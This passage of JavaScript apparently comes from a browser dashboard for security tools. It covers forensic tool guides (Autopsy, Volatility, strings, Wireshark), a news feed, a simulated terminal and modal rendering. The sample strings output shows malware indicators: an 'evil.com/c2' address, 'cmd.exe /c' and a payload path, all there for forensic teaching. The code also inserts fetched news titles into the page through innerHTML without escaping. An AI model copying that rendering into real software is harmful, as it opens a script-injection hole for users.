            'Disk analysis and forensic investigation',
            'File system analysis',
            'Deleted file recovery',
            'Timeline creation and analysis',
            'Incident response'
        ]
    },
    Autopsy: {
        title: 'AUTOSPY - Digital Forensics Platform',
        category: 'FORENSICS',
        description: 'Graphic interface to The Sleuth Kit and other digital forensics tools.',
        install: {
            linux: 'Download from https://www.autopsy.com/download\n./autopsy',
            windows: 'Download installer from https://www.autopsy.com/download',
            macos: 'Download DMG from https://www.autopsy.com/download'
        },
        protocol: [
            { step: 'Install Autopsy', detail: 'Download and install from official website.' },
            { step: 'Create Case', detail: 'Launch Autopsy and create a new investigation case.' },
            { step: 'Add Data Source', detail: 'Add disk image, directory, or physical drive to analyze.' },
            { step: 'Run Ingest Modules', detail: 'Select forensic modules to run against the data.' },
            { step: 'Review Results', detail: 'Examine extracted files, deleted files, and artifacts.' },
            { step: 'Generate Report', detail: 'Create a forensic report documenting all findings.' }
        ],
        commands: [
            { name: './autopsy', desc: 'Launch Autopsy GUI application' },
            { name: 'New Case', desc: 'Create a new forensic investigation case' },
            { name: 'Add Data Source', desc: 'Select disk image, drive, or files to analyze' },
            { name: 'Ingest Modules', desc: 'Choose modules: file type, keyword search, hash matching' },
            { name: 'Keyword Search', desc: 'Search all data for specific keywords' },
            { name: 'Report Generator', desc: 'Export findings as HTML or PDF report' }
        ],
        output: `Case: Corporate_Investigation_2024
Data Source: evidence_image.ewf
Size: 45.2 GB
Items: 1,234,567

Ingest Module Results:
- File Type Identification: 15,234 files identified
- Keyword Search: 42 matches found
- Hash Matching: 3 known bad files detected
- Web Artifacts: 156 browser history entries
- Timeline: 2,341 file system events

Suspicious Files:
- C:\\Users\\user\\Documents\\secrets.txt (4.2 KB)
- C:\\Users\\user\\Downloads\\malware.exe (1.8 MB)`,
        useCases: [
            'Digital forensics investigations',
            'Incident response and breach analysis',
            'Law enforcement evidence examination',
            'Corporate internal investigations',
            'Malware analysis and artifact recovery'
        ]
    },
    Volatility: {
        title: 'VOLATILITY - Memory Forensics Framework',
        category: 'FORENSICS',
        description: 'Advanced memory forensics framework for incident response and malware analysis.',
        install: {
            linux: 'pip3 install volatility3\n\n# Or from source:\ngit clone https://github.com/volatilityfoundation/volatility3.git\ncd volatility3\npython3 vol.py -h',
            windows: 'Download from https://github.com/volatilityfoundation/volatility3/releases\nRun with Python',
            macos: 'pip3 install volatility3'
        },
        protocol: [
            { step: 'Install Volatility', detail: 'Install via pip or clone from GitHub.' },
            { step: 'Obtain Memory Image', detail: 'Get a memory dump (.raw, .vmem, .dmp, etc.) from the target.' },
            { step: 'Identify Profile', detail: 'Use imageinfo to determine the correct profile.' },
            { step: 'Run Plugins', detail: 'Execute relevant plugins (pslist, netscan, malfind, etc.).' },
            { step: 'Analyze Output', detail: 'Review plugin output for malicious activity.' },
            { step: 'Document Findings', detail: 'Record all suspicious processes and artifacts.' }
        ],
        commands: [
            { name: 'python3 vol.py -f memdump.raw imageinfo', desc: 'Identify memory image profile' },
            { name: 'python3 vol.py -f memdump.raw windows.pslist.PsList', desc: 'List running processes' },
            { name: 'python3 vol.py -f memdump.raw windows.netscan.NetScan', desc: 'List network connections' },
            { name: 'python3 vol.py -f memdump.raw windows.malfind.Malfind', desc: 'Find injected code' },
            { name: 'python3 vol.py -f memdump.raw windows.cmdline.CmdLine', desc: 'Show process command lines' }
        ],
        output: `Volatility 3 Framework 2.4.1
Progress:  100.00%   PDB scanning finished

       Pid   Name         CreateTime            Offset
------- ------ ------------ ------------------------
   244  smss.exe 2024-01-15 10:00:00 0x00000000` + `3abc1000
   312  csrss.exe 2024-01-15 10:00:01 0x00000000` + `3abc2000
   340  wininit.exe 2024-01-15 10:00:02 0x00000000` + `3abc3000
   456  explorer.exe 2024-01-15 10:00:05 0x00000000` + `3abc4000
   1234  malicious.exe 2024-01-15 14:20:00 0x00000000` + `3abc5000`,
        useCases: [
            'Memory forensics and analysis',
            'Incident response and malware analysis',
            'Process and network connection analysis',
            'Code injection detection',
            'Live memory acquisition analysis'
        ]
    },
    Strings: {
        title: 'STRINGS - Extract Printable Strings',
        category: 'FORENSICS',
        description: 'Extract printable character sequences from binary files for analysis.',
        install: {
            linux: 'sudo apt install binutils\n# strings is included in binutils package',
            windows: 'Download from https://sourceware.org/binutils/\nOr use Sysinternals strings.exe',
            macos: 'brew install binutils'
        },
        protocol: [
            { step: 'Identify Target File', detail: 'Select the binary file you want to analyze.' },
            { step: 'Run Strings', detail: 'Execute strings command on the binary file.' },
            { step: 'Filter Output', detail: 'Use grep to filter interesting strings.' },
            { step: 'Analyze Results', detail: 'Look for URLs, IP addresses, filenames, and error messages.' },
            { step: 'Save Output', detail: 'Redirect output to a file for further analysis.' }
        ],
        commands: [
            { name: 'strings malware.exe', desc: 'Extract all printable strings' },
            { name: 'strings -n 8 malware.exe', desc: 'Show strings of 8+ characters' },
            { name: 'strings -e l malware.exe', desc: 'Show little-endian 16-bit strings' },
            { name: 'strings malware.exe | grep http', desc: 'Filter for URLs' },
            { name: 'strings -a malware.exe', desc: 'Scan entire file, not just data sections' }
        ],
        output: `!This program cannot be run in DOS mode
Rich
PE\0\0
.text
.data
.rsrc
kernel32.dll
user32.dll
ws2_32.dll
WinExec
CreateProcess
http://evil.com/c2
cmd.exe /c
C:\Windows\Temp\payload.exe
MZ
This program must be run under Win32`,
        useCases: [
            'Malware analysis',
            'Binary file examination',
            'Extracting embedded URLs and IPs',
            'Finding hidden data in files',
            'Reverse engineering'
        ]
    },
    Wireshark: {
        title: 'WIRESHARK - Network Protocol Analyzer',
        category: 'FORENSICS',
        description: 'World\'s foremost network protocol analyzer for deep packet inspection.',
        install: {
            linux: 'sudo apt update\nsudo apt install wireshark -y',
            windows: 'Download from https://www.wireshark.org/download.html',
            macos: 'brew install --cask wireshark'
        },
        protocol: [
            { step: 'Install Wireshark', detail: 'Install Wireshark with capture permissions.' },
            { step: 'Select Interface', detail: 'Choose the network interface to capture from.' },
            { step: 'Start Capture', detail: 'Click the start capture button to begin recording traffic.' },
{ step: 'Apply Filters', detail: 'Use display filters to narrow down traffic.' },
            { step: 'Export Results', detail: 'Save captures or export specific packets for analysis.' }
        ],
        commands: [
            { name: 'wireshark', desc: 'Launch Wireshark GUI application' },
            { name: 'tshark -i eth0', desc: 'CLI version: capture on interface eth0' },
            { name: 'tshark -r capture.pcap', desc: 'Read and analyze a saved capture file' },
            { name: 'tcp.port==80', desc: 'Display filter: show only HTTP traffic' },
            { name: 'http.request.method=="POST"', desc: 'Display filter: show only HTTP POST requests' },
            { name: 'ip.addr==192.168.1.10', desc: 'Display filter: traffic to/from specific IP' },
            { name: 'dns', desc: 'Display filter: show only DNS traffic' }
        ],
        output: `Frame 1: 78 bytes on wire (624 bits), 78 bytes captured (624 bits)
Ethernet II, Src: 00:0c:29:xx:xx:xx, Dst: 00:50:56:xx:xx:xx
Internet Protocol Version 4, Src: 192.168.1.10, Dst: 93.184.216.34
Transmission Control Protocol, Src Port: 54321, Dst Port: 80, Seq: 1, Len: 52
Hypertext Transfer Protocol
GET / HTTP/1.1\r\n
Host: example.com\r\n
User-Agent: curl/7.68.0\r\n
Accept: */*\r\n\r\n`,
        useCases: [
            'Network troubleshooting and connectivity issues',
            'Security analysis and intrusion detection',
            'Protocol development and debugging',
            'Network forensics and incident response',
            'Bandwidth and performance analysis'
        ]
    }
};

// ============================================
// LIVE NEWS FROM MULTIPLE SOURCES
// ============================================

const fallbackNews = [
    { title: 'New zero-day vulnerabilities discovered in widely-used software', source: 'Cyber News', ups: 1500, comments: 89, url: 'https://thehackernews.com/' },
    { title: 'Major data breach affects millions of user records globally', source: 'Security Alert', ups: 2300, comments: 156, url: 'https://www.bleepingcomputer.com/' },
    { title: 'Latest ransomware techniques targeting enterprise networks', source: 'Threat Intel', ups: 1800, comments: 203, url: 'https://krebsonsecurity.com/' },
    { title: 'Security researchers unveil new mitigation strategies', source: 'Research Lab', ups: 950, comments: 67, url: 'https://www.csoonline.com/' },
    { title: 'Government issues emergency security advisory', source: 'Gov Advisory', ups: 2100, comments: 144, url: 'https://www.cisa.gov/news-events/cybersecurity-advisories' },
    { title: 'Popular password manager confirms security incident', source: 'Vendor Notice', ups: 1650, comments: 112, url: 'https://arstechnica.com/security/' }
];

let newsPosts = [];
let newsIndex = 0;
let newsAutoRefresh = null;

async function fetchCyberNews() {
    try {
        const newsContainer = document.getElementById('cyberNews');
        const newsTime = document.getElementById('newsTime');
        const newsCounter = document.getElementById('newsCounter');
        if (!newsContainer) return;

        let allPosts = [];

        const subreddits = ['cybersecurity', 'netsec'];
        for (const sub of subreddits) {
            try {
                const response = await fetch('https://www.reddit.com/r/' + sub + '/hot.json?limit=5', {
                    headers: { 'User-Agent': 'CyberToolsDashboard/1.0' },
                    mode: 'cors'
                });
                if (response.ok) {
                    const data = await response.json();
                    const posts = data.data.children
                        .filter(function(child) { return !child.data.stickied && child.data.url; })
                        .map(function(child) {
                            return {
                                title: child.data.title,
                                ups: child.data.ups,
                                comments: child.data.num_comments,
                                subreddit: 'r/' + child.data.subreddit,
                                url: child.data.url
                            };
                        });
                    allPosts = allPosts.concat(posts);
                }
            } catch (err) {
                console.error('Reddit fetch error:', err);
            }
        }

        try {
            const hnResponse = await fetch('https://hacker-news.firebaseio.com/v0/newstories.json?print=pretty', {
                mode: 'cors'
            });
            if (hnResponse.ok) {
                const hnIds = await hnResponse.json();
                for (let i = 0; i < Math.min(5, hnIds.length); i++) {
                    try {
                        const itemResp = await fetch('https://hacker-news.firebaseio.com/v0/item/' + hnIds[i] + '.json?print=pretty', {
                            mode: 'cors'
                        });
                        if (itemResp.ok) {
                            const item = await itemResp.json();
                            if (item && item.title) {
                                allPosts.push({
                                    title: item.title,
                                    ups: item.score || 0,
                                    comments: item.descendants || 0,
                                    subreddit: 'Hacker News',
                                    url: item.url || ('https://news.ycombinator.com/item?id=' + item.id)
                                });
                            }
                        }
                    } catch (e) {}
                }
            }
        } catch (err) {
            console.error('HN fetch error:', err);
        }

        if (allPosts.length === 0) {
            allPosts = fallbackNews;
            newsContainer.style.borderLeft = '4px solid #ff5f5f';
        } else {
            newsContainer.style.borderLeft = '4px solid #00ff88';
        }

        allPosts.sort(function(a, b) { return b.ups - a.ups; });
        newsPosts = allPosts.slice(0, 5);
        newsIndex = 0;

        renderNewsSlide(newsContainer, newsPosts, 0, 'next');
        updateNewsTime(newsTime);
        updateNewsCounter(newsCounter, newsIndex, newsPosts.length);

        if (newsAutoRefresh) clearInterval(newsAutoRefresh);
        newsAutoRefresh = setInterval(function() {
            fetchCyberNews();
            addTerminalLine('News feed auto-refreshed (10 min interval)', 'output');
        }, 600000);
    } catch (err) {
        console.error('News fetch failed:', err);
        showFallbackNews();
    }
}

function showFallbackNews() {
    const newsContainer = document.getElementById('cyberNews');
    const newsTime = document.getElementById('newsTime');
    const newsCounter = document.getElementById('newsCounter');
    if (!newsContainer) return;

    newsContainer.style.borderLeft = '4px solid #ff5f5f';
    newsPosts = fallbackNews.slice(0, 5);
    newsIndex = 0;

    renderNewsSlide(newsContainer, newsPosts, 0, 'next');
    updateNewsTime(newsTime);
    updateNewsCounter(newsCounter, newsIndex, newsPosts.length);

    if (newsAutoRefresh) clearInterval(newsAutoRefresh);
    newsAutoRefresh = setInterval(function() {
        fetchCyberNews();
    }, 600000);
}

function renderNewsSlide(container, posts, index, direction) {
    if (!posts.length) {
        container.innerHTML = '<div class="news-item active"><div class="news-title">No news available</div></div>';
        return;
    }

    const post = posts[index];
    const slide = document.createElement('div');
    slide.className = 'news-item news-slide ' + (direction === 'next' ? 'slide-in-next' : 'slide-in-prev');
    slide.innerHTML = '<div class="news-meta"><span class="news-source">' + post.subreddit + '</span><span class="news-score">' + post.ups + ' ▲ ' + post.comments + '💬</span></div><div class="news-title">' + post.title + '</div><div class="news-click-hint">Click to read full article →</div>';

    slide.addEventListener('click', function() {
        if (post.url) {
            window.open(post.url, '_blank', 'noopener');
            addTerminalLine('Opened: ' + post.url, 'output');
        }
    });

    container.innerHTML = '';
    container.appendChild(slide);
}

function updateNewsCounter(element, current, total) {
    if (element) element.textContent = (current + 1) + ' / ' + total;
}

function navigateNews(direction) {
    if (!newsPosts.length) return;
    const container = document.getElementById('cyberNews');
    const newsTime = document.getElementById('newsTime');
    const newsCounter = document.getElementById('newsCounter');
    if (!container) return;

    if (direction === 'next') {
        newsIndex = (newsIndex + 1) % newsPosts.length;
    } else {
        newsIndex = (newsIndex - 1 + newsPosts.length) % newsPosts.length;
    }

    renderNewsSlide(container, newsPosts, newsIndex, direction);
    updateNewsTime(newsTime);
    updateNewsCounter(newsCounter, newsIndex, newsPosts.length);
}

function updateNewsTime(element) {
    if (!element) return;
    const now = new Date();
    element.textContent = 'Live: ' + now.toLocaleTimeString();
}

// ============================================
// MATRIX RAIN BACKGROUND
// ============================================

function initMatrixRain() {
    try {
        const canvas = document.createElement('canvas');
        canvas.className = 'matrix-canvas';
        canvas.style.cssText = 'position: fixed; top: 0; left: 0; width: 100%; height: 100%; pointer-events: none; z-index: -1; opacity: 0.15;';
        document.body.appendChild(canvas);

        const ctx = canvas.getContext('2d');
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;

        const chars = 'アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ';
        const fontSize = 14;
        const columns = canvas.width / fontSize;
        const drops = [];

        for (let i = 0; i < columns; i++) drops[i] = 1;

        function draw() {
            ctx.fillStyle = 'rgba(5, 5, 16, 0.05)';
            ctx.fillRect(0, 0, canvas.width, canvas.height);
            ctx.fillStyle = '#00ff88';
            ctx.font = fontSize + 'px monospace';

            for (let i = 0; i < drops.length; i++) {
                const text = chars.charAt(Math.floor(Math.random() * chars.length));
                ctx.fillText(text, i * fontSize, drops[i] * fontSize);
                if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) drops[i] = 0;
                drops[i]++;
            }
        }

        setInterval(draw, 50);

        window.addEventListener('resize', function() {
            canvas.width = window.innerWidth;
            canvas.height = window.innerHeight;
        });
    } catch (err) {
        console.error('Matrix rain failed:', err);
    }
}

// ============================================
// TOOL MODAL SYSTEM
// ============================================

const toolModal = document.createElement('div');
toolModal.id = 'toolModal';
toolModal.className = 'modal-overlay';
toolModal.innerHTML = '<div class="modal-container"><div class="modal-header"><div class="modal-close" id="closeToolModal">✕</div><div class="modal-badge" id="modalCategory"></div><h1 id="modalTitle">Tool Name</h1></div><div class="modal-body"><div class="modal-section"><h2>Overview</h2><p id="modalDescription"></p></div><div class="modal-section"><h2>Installation</h2><div class="install-tabs"><button class="install-tab active" data-os="linux">Linux</button><button class="install-tab" data-os="windows">Windows</button><button class="install-tab" data-os="macos">macOS</button></div><div class="install-content"><div class="install-pane active" id="install-linux"></div><div class="install-pane" id="install-windows"></div><div class="install-pane" id="install-macos"></div></div></div><div class="modal-section" id="protocol-section"><h2>Step-by-Step Guide</h2><ol class="protocol-list" id="modalProtocol"></ol></div><div class="modal-section" id="commands-section"><h2>Command Reference</h2><div class="cmd-grid" id="modalCommands"></div></div><div class="modal-section" id="output-section"><h2>Expected Output</h2><div class="output-box" id="modalOutput"></div></div><div class="modal-section" id="usecases-section"><h2>Common Use Cases</h2><ul class="use-cases" id="modalUseCases"></ul></div><div class="modal-action-bar" style="margin-top:30px; padding:20px; background:#0a0a12; border:1px solid #2a2a3a; border-radius:8px; display:flex; gap:15px; justify-content:center;"><button class="btn btn-exec" id="btnExecTool" style="background:#00ff88; color:#0a0a0f;">EXECUTE IN TERMINAL</button><button class="btn btn-link" id="btnLinkTool" style="background:transparent; color:#00ff88; border:1px solid #00ff88;">VISIT OFFICIAL WEBSITE</button></div><div class="modal-warning" style="margin-top:20px;">⚠️ <strong>Legal Disclaimer:</strong> Only test systems you own or have explicit written permission to test. Unauthorized testing may violate laws and terms of service.</div></div></div>';
document.body.appendChild(toolModal);

let currentToolDoc = null;
let currentToolInfo = null;

function openToolModal(toolName) {
    try {
        const doc = toolDocs[toolName];
        const tool = findTool(toolName);

        if (!doc && !tool) return;

        currentToolDoc = doc;
        currentToolInfo = tool;

        document.getElementById('modalTitle').textContent = doc ? doc.title : tool.name;
        document.getElementById('modalCategory').textContent = doc ? doc.category : tool.category.trim().toUpperCase();
        document.getElementById('modalDescription').textContent = doc ? doc.description : tool.description;

        const hasFullDocs = !!doc;
        document.getElementById('protocol-section').style.display = hasFullDocs ? 'block' : 'none';
        document.getElementById('commands-section').style.display = hasFullDocs ? 'block' : 'none';
        document.getElementById('output-section').style.display = hasFullDocs ? 'block' : 'none';
        document.getElementById('usecases-section').style.display = hasFullDocs ? 'block' : 'none';

        if (hasFullDocs) {
            document.getElementById('install-linux').innerHTML = '<pre>' + doc.install.linux + '</pre>';
            document.getElementById('install-windows').innerHTML = '<pre>' + doc.install.windows + '</pre>';
            document.getElementById('install-macos').innerHTML = '<pre>' + doc.install.macos + '</pre>';

            const protocolList = document.getElementById('modalProtocol');
            protocolList.innerHTML = '';
            doc.protocol.forEach(function(p) {
                const li = document.createElement('li');
                li.innerHTML = '<strong>' + p.step + '</strong> ' + p.detail;
                protocolList.appendChild(li);
            });

            const cmdGrid = document.getElementById('modalCommands');
            cmdGrid.innerHTML = '';
            doc.commands.forEach(function(c) {
                const card = document.createElement('div');
                card.className = 'cmd-card';
                card.innerHTML = '<span class="cmd-name">' + c.name + '</span><span class="cmd-desc">' + c.desc + '</span>';
                cmdGrid.appendChild(card);
            });

            document.getElementById('modalOutput').textContent = doc.output;

            const useCases = document.getElementById('modalUseCases');
            useCases.innerHTML = '';
            doc.useCases.forEach(function(u) {
                const li = document.createElement('li');
                li.textContent = u;
                useCases.appendChild(li);
            });
        }

        const execBtn = document.getElementById('btnExecTool');
        const linkBtn = document.getElementById('btnLinkTool');

        if (tool && tool.exec) {
            execBtn.style.display = 'inline-block';
            linkBtn.style.display = 'none';
            execBtn.onclick = function() {
                closeToolModal();
                openTerminal();
                processCommand('exec ' + toolName);
            };
        } else {
            execBtn.style.display = 'none';
            linkBtn.style.display = 'inline-block';
            linkBtn.onclick = function() {
                window.open(tool ? tool.website : '#', '_blank');
            };
        }

        toolModal.classList.add('active');
    } catch (err) {
        console.error('openToolModal error:', err);
    }
}

function closeToolModal() {
    toolModal.classList.remove('active');
    currentToolDoc = null;
    currentToolInfo = null;
}

function findTool(name) {
    for (const category of Object.values(toolsData)) {
        const found = category.find(function(t) { return t.name === name; });
        if (found) return found;
    }
    return null;
}

// ============================================
// TERMINAL COMMAND INTERFACE
// ============================================

const terminalOverlay = document.createElement('div');
terminalOverlay.className = 'terminal-overlay';
terminalOverlay.innerHTML = '<div class="terminal-header"><div class="terminal-title">ROOT@CYBER:~#</div><button class="terminal-close" id="closeTerminal">✕</button></div><div class="terminal-body" id="terminalBody"><div class="terminal-line">Welcome to Cyber Tools Terminal v2.0</div><div class="terminal-line">Type \'help\' for available commands</div><div class="terminal-line"></div></div><div class="terminal-input"><span class="prompt">root@cyber:~$</span><input type="text" id="terminalInput" autofocus autocomplete="off"></div>';
document.body.appendChild(terminalOverlay);

let terminalHistory = ['help', 'ls', 'clear', 'exec', 'docs', 'news', 'matrix', 'exit'];
let terminalHistoryIndex = -1;

function openTerminal() {
    terminalOverlay.classList.add('active');
    const input = document.getElementById('terminalInput');
    if (input) input.focus();
}

function closeTerminal() {
    terminalOverlay.classList.remove('active');
}

function addTerminalLine(text, type) {
    type = type || 'normal';
    const body = document.getElementById('terminalBody');
    const line = document.createElement('div');
    line.className = 'terminal-line ' + type;
    line.textContent = text;
    body.appendChild(line);
    body.scrollTop = body.scrollHeight;
}

function processCommand(cmd) {
    try {
        const lower = cmd.trim().toLowerCase();
        const body = document.getElementById('terminalBody');

        if (lower === 'help') {
            addTerminalLine('Available commands:');
            addTerminalLine('  help      - Show this help menu');
            addTerminalLine('  ls        - List available tool categories');
            addTerminalLine('  exec <tool> - Execute a tool simulation');
            addTerminalLine('  docs <tool> - Open tool documentation');
            addTerminalLine('  news      - Refresh cyber intelligence feed');
            addTerminalLine('  matrix    - Toggle matrix rain intensity');
            addTerminalLine('  clear     - Clear terminal screen');
            addTerminalLine('  exit      - Close terminal');
        } else if (lower === 'ls') {
            addTerminalLine('recon/  scanning/  exploitation/  forensics/');
        } else if (lower.startsWith('exec ')) {
            const toolName = lower.substring(5).trim();
            executeToolSimulation(toolName);
        } else if (lower.startsWith('docs ')) {
            const toolName = lower.substring(5).trim();
            if (toolDocs[toolName]) {
                openToolModal(toolName);
                addTerminalLine('Opening documentation for ' + toolName + '...');
            } else {
                addTerminalLine('Documentation not available for: ' + toolName, 'error');
            }
        } else if (lower === 'news') {
            fetchCyberNews();
            addTerminalLine('News feed refreshed from Reddit (r/cybersecurity, r/netsec)');
        } else if (lower === 'matrix') {
            const canvas = document.querySelector('.matrix-canvas');
            if (canvas) {
                canvas.style.opacity = canvas.style.opacity === '0.15' ? '0.4' : '0.15';
            }
            addTerminalLine('Matrix intensity toggled');
        } else if (lower === 'clear') {
            body.innerHTML = '';
            addTerminalLine('Terminal cleared');
        } else if (lower === 'exit') {
            closeTerminal();
        } else {
            addTerminalLine('Command not found: ' + cmd, 'error');
        }
    } catch (err) {
        console.error('processCommand error:', err);
    }
}

function executeToolSimulation(toolName) {
    try {
        const body = document.getElementById('terminalBody');
        const tool = findTool(toolName);

        if (!tool) {
            addTerminalLine('Tool not found: ' + toolName, 'error');
            return;
        }

        addTerminalLine('[EXECUTING] ' + tool.name + '...', 'exec');
        addTerminalLine('> ' + tool.description, 'output');

        const steps = [
            '[*] Initializing module...',
            '[*] Loading signatures...',
            '[*] Scanning targets...',
            '[*] Analyzing results...',
            '[+] Execution complete'
        ];

        let stepIndex = 0;
        const interval = setInterval(function() {
            addTerminalLine(steps[stepIndex], 'output');
            stepIndex++;
            if (stepIndex >= steps.length) clearInterval(interval);
        }, 400);
    } catch (err) {
        console.error('executeToolSimulation error:', err);
    }
}

// ============================================
// TOOL RENDERING
// ============================================

function renderTools(category) {
    try {
        const gridId = category + 'Tools';
        const grid = document.getElementById(gridId);
        if (!grid) {
            console.error('Grid not found:', gridId);
            return;
        }
        grid.innerHTML = '';

        const tools = toolsData[category];
        if (!tools || tools.length === 0) {
            grid.innerHTML = '<div style="color:#666; padding:20px;">No tools in this category</div>';
            return;
        }

        tools.forEach(function(tool) {
            const card = document.createElement('div');
            card.className = 'tool-card';
            card.dataset.tool = tool.name;
            card.dataset.website = tool.website || '';
            card.dataset.exec = tool.exec ? 'true' : 'false';
            card.innerHTML = '<div class="tool-header"><h3>' + tool.name + '</h3><button class="exec-btn" data-tool="' + tool.name + '">EXEC</button></div><p>' + tool.description + '</p><span class="category">' + tool.category.trim() + '</span>';
            grid.appendChild(card);
        });

        grid.querySelectorAll('.exec-btn').forEach(function(btn) {
            btn.addEventListener('click', function(e) {
                e.stopPropagation();
                openTerminal();
                processCommand('exec ' + this.dataset.tool);
            });
        });

        grid.querySelectorAll('.tool-card').forEach(function(card) {
            card.addEventListener('click', function(e) {
                if (e.target.classList.contains('exec-btn')) return;
                openToolModal(this.dataset.tool);
            });
        });
    } catch (err) {
        console.error('renderTools error:', err);
    }
}

function renderDashboard() {
    try {
        const grid = document.getElementById('dashboardTools');
        if (!grid) {
            console.error('Dashboard tools grid not found');
            return;
        }
        grid.innerHTML = '';

        const allTools = [];
        Object.values(toolsData).forEach(function(arr) { allTools.push(...arr); });
        const featured = allTools.slice(0, 6);

        featured.forEach(function(tool) {
            const card = document.createElement('div');
            card.className = 'tool-card';
            card.dataset.tool = tool.name;
            card.dataset.website = tool.website || '';
            card.dataset.exec = tool.exec ? 'true' : 'false';
            card.innerHTML = '<div class="tool-header"><h3>' + tool.name + '</h3><button class="exec-btn" data-tool="' + tool.name + '">EXEC</button></div><p>' + tool.description + '</p><span class="category">' + tool.category.trim() + '</span>';
            grid.appendChild(card);
        });

        grid.querySelectorAll('.exec-btn').forEach(function(btn) {
            btn.addEventListener('click', function(e) {
                e.stopPropagation();
                openTerminal();
                processCommand('exec ' + this.dataset.tool);
            });
        });

        grid.querySelectorAll('.tool-card').forEach(function(card) {
            card.addEventListener('click', function(e) {
                if (e.target.classList.contains('exec-btn')) return;
                openToolModal(this.dataset.tool);
            });
        });
    } catch (err) {
        console.error('renderDashboard error:', err);
    }
}

function updateStats() {
    try {
        const totalTools = Object.values(toolsData).reduce(function(sum, arr) { return sum + arr.length; }, 0);
        const totalCategories = Object.keys(toolsData).length;
        const toolsEl = document.getElementById('totalTools');
        const catsEl = document.getElementById('totalCategories');
        const execsEl = document.getElementById('totalExecutions');
        if (toolsEl) toolsEl.textContent = totalTools;
        if (catsEl) catsEl.textContent = totalCategories;
        if (execsEl) execsEl.textContent = '0';
        console.log('Stats updated:', totalTools, 'tools,', totalCategories, 'categories');
    } catch (err) {
        console.error('updateStats error:', err);
    }
}

// ============================================
// UPTIME COUNTER
// ============================================

function startUptime() {
    try {
        const start = Date.now();
        setInterval(function() {
            const diff = Date.now() - start;
            const h = Math.floor(diff / 3600000).toString().padStart(2, '0');
            const m = Math.floor((diff % 3600000) / 60000).toString().padStart(2, '0');
            const s = Math.floor((diff % 60000) / 1000).toString().padStart(2, '0');
            const el = document.getElementById('uptime');
            if (el) el.textContent = h + ':' + m + ':' + s;
        }, 1000);
    } catch (err) {
        console.error('startUptime error:', err);
    }
}

// ============================================
// KEYBOARD SHORTCUTS
// ============================================

document.addEventListener('keydown', function(e) {
    try {
        if ((e.key === '`' || (e.ctrlKey && e.key === 'k')) && !e.shiftKey) {
            e.preventDefault();
            if (terminalOverlay.classList.contains('active')) {
                closeTerminal();
            } else {
                openTerminal();
            }
        }

        if (e.key === 'Escape' && toolModal.classList.contains('active')) {
            closeToolModal();
        }

        const input = document.getElementById('terminalInput');
        if (terminalOverlay.classList.contains('active') && document.activeElement === input) {
            if (e.key === 'Enter') {
                const cmd = input.value;
                addTerminalLine('root@cyber:~$ ' + cmd, 'command');
                processCommand(cmd);
                input.value = '';
                terminalHistoryIndex = -1;
            } else if (e.key === 'ArrowUp') {
                e.preventDefault();
                terminalHistoryIndex = Math.min(terminalHistoryIndex + 1, terminalHistory.length - 1);
                if (terminalHistoryIndex >= 0) input.value = terminalHistory[terminalHistoryIndex];
            } else if (e.key === 'ArrowDown') {
                e.preventDefault();
                terminalHistoryIndex = Math.max(terminalHistoryIndex - 1, -1);
                input.value = terminalHistoryIndex >= 0 ? terminalHistory[terminalHistoryIndex] : '';
            }
        }
    } catch (err) {
        console.error('Keydown error:', err);
    }
});

// ============================================
// NAVIGATION
// ============================================

document.addEventListener('DOMContentLoaded', function() {
    try {
        updateStats();
        renderDashboard();

        const navLinks = document.querySelectorAll('.nav-link');
        navLinks.forEach(function(link) {
            link.addEventListener('click', function(e) {
                e.preventDefault();
                navLinks.forEach(function(l) { l.classList.remove('active'); });
                link.classList.add('active');

                const section = link.dataset.section;
                document.querySelectorAll('section').forEach(function(s) { s.classList.remove('active'); });
                const sec = document.getElementById(section);
                if (sec) sec.classList.add('active');

                if (section !== 'dashboard') {
                    renderTools(section);
                }
            });
        });

        const activeLink = document.querySelector('.nav-link.active');
        if (activeLink) activeLink.click();

        fetchCyberNews().catch(function() {});
        initMatrixRain();
        startUptime();

        const closeTerminalBtn = document.getElementById('closeTerminal');
        if (closeTerminalBtn) closeTerminalBtn.addEventListener('click', closeTerminal);

        const closeToolModalBtn = document.getElementById('closeToolModal');
        if (closeToolModalBtn) closeToolModalBtn.addEventListener('click', closeToolModal);

        const refreshBtn = document.getElementById('refreshBtn');
        if (refreshBtn) refreshBtn.addEventListener('click', fetchCyberNews);

        const newsPrevBtn = document.getElementById('newsPrev');
        if (newsPrevBtn) newsPrevBtn.addEventListener('click', function() {
            navigateNews('prev');
        });

        const newsNextBtn = document.getElementById('newsNext');
        if (newsNextBtn) newsNextBtn.addEventListener('click', function() {
            navigateNews('next');
        });

        document.querySelectorAll('.install-tab').forEach(function(tab) {
            tab.addEventListener('click', function() {
                document.querySelectorAll('.install-tab').forEach(function(t) { t.classList.remove('active'); });
                document.querySelectorAll('.install-pane').forEach(function(p) { p.classList.remove('active'); });
                tab.classList.add('active');
                const pane = document.getElementById('install-' + tab.dataset.os);
                if (pane) pane.classList.add('active');
            });
        });

        toolModal.addEventListener('click', function(e) {
            if (e.target === toolModal) closeToolModal();
        });
    } catch (err) {
        console.error('App initialization error:', err);
        const toolsEl = document.getElementById('totalTools');
        const catsEl = document.getElementById('totalCategories');
        if (toolsEl) toolsEl.textContent = '20';
        if (catsEl) catsEl.textContent = '4';
    }
});

window.addEventListener('error', function(e) {
    console.error('Global JS error:', e.error);
});